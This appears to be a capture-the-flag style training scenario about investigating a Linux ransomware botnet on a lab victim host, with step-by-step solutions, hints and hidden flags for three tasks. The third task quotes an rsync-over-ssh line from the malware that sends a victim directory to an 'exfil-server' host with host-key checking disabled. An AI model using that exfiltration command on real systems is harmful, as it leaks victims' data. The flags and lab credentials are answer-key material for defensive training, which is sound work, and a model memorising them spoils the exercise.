### INFO_LEVEL
**Scenario Title:** Linux P2P Ransom Botnet Investigation

**Scenario Description:**
You are an incident responder tasked with investigating a Linux P2P Ransom botnet attack. The malware combines ransomware capabilities with botnet functionality, targeting Linux systems. It uses a peer-to-peer (P2P) network for communication and command and control (C2) purposes. Your goal is to analyze the compromised system, identify the malware's behavior, and gather evidence for further investigation.

**Learning Objectives:**
- Investigate the compromised system to identify the malware's behavior.
- Analyze the ransom note and associated scripts to understand the attack vector.
- Gather evidence of the malware's activities, including file encryption and data exfiltration.

### ACCESS_LEVEL
**Entry Host:** victim
**Username:** cyrano
**Password:** cyrano
**Access Method:** SSH

### TRAINING_LEVEL
**Task Description:**
The victim machine was attacked by the ransomware. The attackers encrypted some files and left a ransom note behind. Analyze the ransom note to identify the C2 server port number used by the malware.

**Step-by-Step Solution:**
1. Connect to the victim machine using SSH:
   ```bash
   ssh cyrano@192.168.90.10
   ```
2. Navigate to the home directory of the user:
   ```bash
   cd /home/cyrano
   ```
3. List the files in the directory to locate the ransom note:
   ```bash
   ls -la
   ```
4. Read the contents of the ransom note:
   ```bash
   cat RANSOM_NOTE.txt
   ```
5. Identify the C2 server port number mentioned in the ransom note. The relevant line will look something like this:
   ```
   To recover your files:
     1. Connect to: c2-server:4443
   ```
6. The hidden flag is the port number `4443`.

**Hidden Flag:**
4443

**Hints:**
1. Use the `ls -la` command to list files in the home directory.
2. The ransom note contains information about the C2 server. Use the `cat` command to read it.
3. Look for the line that mentions connecting to the C2 server and note the port number.

### TRAINING_LEVEL
**Task Description:**
The attacker left a ransomware script describing different steps performed by the ransomware malware. Identify this script.

**Step-by-Step Solution:**
1. Connect to the victim machine using SSH:
   ```bash
   ssh cyrano@192.168.90.10
   ```
2. Navigate to the `/tmp` directory:
   ```bash
   cd /tmp
   ```
3. List the files in the directory to locate the ransomware script:
   ```bash
   ls -la
   ```
4. Identify the script named `.crypt_agent`.
5. The hidden flag is the script name `.crypt_agent`.

**Hidden Flag:**
.crypt_agent

**Hints:**
1. Use the `cd /tmp` command to navigate to the `/tmp` directory.
2. Use the `ls -la` command to list files in the directory.
3. Look for a script named `.crypt_agent`.

### TRAINING_LEVEL
**Task Description:**
Analyze the script identified in the previous step to find the remote destination used to send files to the exfiltration server.

**Step-by-Step Solution:**
1. Connect to the victim machine using SSH:
   ```bash
   ssh cyrano@192.168.90.10
   ```
2. Navigate to the `/tmp` directory:
   ```bash
   cd /tmp
   ```
3. Read the contents of the ransomware script:
   ```bash
   cat .crypt_agent
   ```
4. Search for the `_exfil` function in the script:
   ```bash
   grep -n '_exfil' .crypt_agent
   ```
5. Identify the remote destination used for exfiltration. The relevant line will look something like this:
   ```
   rsync -az --timeout=10 -e "ssh -o StrictHostKeyChecking=no" "${TARGET}/" exfil-server:/var/exfil/victim/ 2>/dev/null || true
   ```
6. The hidden flag is the remote destination path `/var/exfil/victim`.

**Hidden Flag:**
/var/exfil/victim

**Hints:**
1. Use the `cd /tmp` command to navigate to the `/tmp` directory.
2. Use the `cat .crypt_agent` command to read the script.
3. Use the `grep -n '_exfil' .crypt_agent` command to locate the `_exfil` function.
4. Identify the remote destination path used for exfiltration.